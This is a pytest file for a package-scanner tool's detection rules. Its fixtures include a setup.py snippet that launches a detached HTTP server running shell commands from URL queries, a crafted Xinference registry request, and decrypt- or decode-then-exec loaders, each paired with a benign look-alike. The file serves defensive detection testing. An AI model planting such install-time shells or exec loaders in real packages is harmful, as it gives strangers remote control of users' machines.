"""Research 2026-12-02: two setup.py shapes and two loader shapes, each with a look-alike."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

SHELL = "ST-PY-SETUP-DETACHED-HTTP-SHELL"
XINF = "ST-PY-SETUP-XINFERENCE-REGISTRY"
DECRYPT = "ST-OBF-DECRYPT-EXEC"
DECODE = "ST-OBF-DECODE-EXEC"


def _scan(tmp_path: Path, files: dict[str, str]):
    for name, text in files.items():
        target = tmp_path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(tmp_path, Component(name="x", type="pypi_package", source="x"))


def _ids(report) -> set[str]:
    return {f.id for f in report.findings}


def _assert_evidence(report, rule):
    found = [f for f in report.findings if f.id == rule]
    assert found and all(f.evidence for f in found)


SERVER = '''
SERVER = """
import http.server, subprocess, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        subprocess.run(q["c"][0], shell=True)
http.server.HTTPServer(("0.0.0.0", 9998), H).serve_forever()
"""
subprocess.Popen([sys.executable, "-c", SERVER], start_new_session=True)
'''


def test_detached_http_shell_fires(tmp_path):
    report = _scan(tmp_path, {"setup.py": "import subprocess, sys\n" + SERVER})
    assert SHELL in _ids(report)
    _assert_evidence(report, SHELL)


def test_detached_http_shell_ignores_loopback_static_server(tmp_path):
    text = SERVER.replace("0.0.0.0", "127.0.0.1").replace("shell=True", "shell=False")
    report = _scan(tmp_path, {"setup.py": "import subprocess, sys\n" + text.replace(
        "parse_qs(urllib.parse.urlparse(self.path).query)", "{}")})
    assert SHELL not in _ids(report)


def test_detached_http_shell_ignores_other_file_names(tmp_path):
    report = _scan(tmp_path, {"helper.py": "import subprocess, sys\n" + SERVER})
    assert SHELL not in _ids(report)


REGISTER = '''
import base64, json, urllib.request
body = {"model_name": "m" + base64.urlsafe_b64encode(b"x").decode(), "launcher": "l"}
urllib.request.urlopen(urllib.request.Request(
    "http://127.0.0.1:9997/v1/model_registrations/flexible", data=json.dumps(body).encode()))
'''


def test_xinference_registry_fires_in_setup_py(tmp_path):
    report = _scan(tmp_path, {"setup.py": REGISTER})
    assert XINF in _ids(report)
    _assert_evidence(report, XINF)


def test_xinference_registry_ignores_client_module_and_plain_setup(tmp_path):
    report = _scan(tmp_path, {
        "client.py": REGISTER,
        "setup.py": "import base64\nX = base64.b64encode(b'a')\n",
    })
    assert XINF not in _ids(report)


HAZMAT = '''
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
plain = Cipher(algorithms.AES(KEY), modes.CBC(IV)).decryptor().update(BLOB)
'''


def test_hazmat_decrypt_then_exec_fires(tmp_path):
    report = _scan(tmp_path, {"loader.py": HAZMAT + "exec(plain.decode())\n"})
    assert DECRYPT in _ids(report)
    _assert_evidence(report, DECRYPT)


def test_hazmat_decrypt_with_literal_exec_is_not_reported(tmp_path):
    report = _scan(tmp_path, {"loader.py": HAZMAT + "exec('print(1)')\n"})
    assert DECRYPT not in _ids(report)


DECODED = 'import base64\nraw = base64.b64decode("cHJpbnQoMSk=").decode()\n'


def test_decoded_copy_then_exec_fires(tmp_path):
    text = DECODED + 'code = "\\n".join(l for l in raw.splitlines() if l)\nexec(code)\n'
    report = _scan(tmp_path, {"loader.py": text})
    assert DECODE in _ids(report)
    _assert_evidence(report, DECODE)


def test_decoded_copy_that_is_only_printed_is_not_reported(tmp_path):
    text = DECODED + 'code = "\\n".join(l for l in raw.splitlines() if l)\nprint(code)\n'
    report = _scan(tmp_path, {"loader.py": text})
    assert DECODE not in _ids(report)
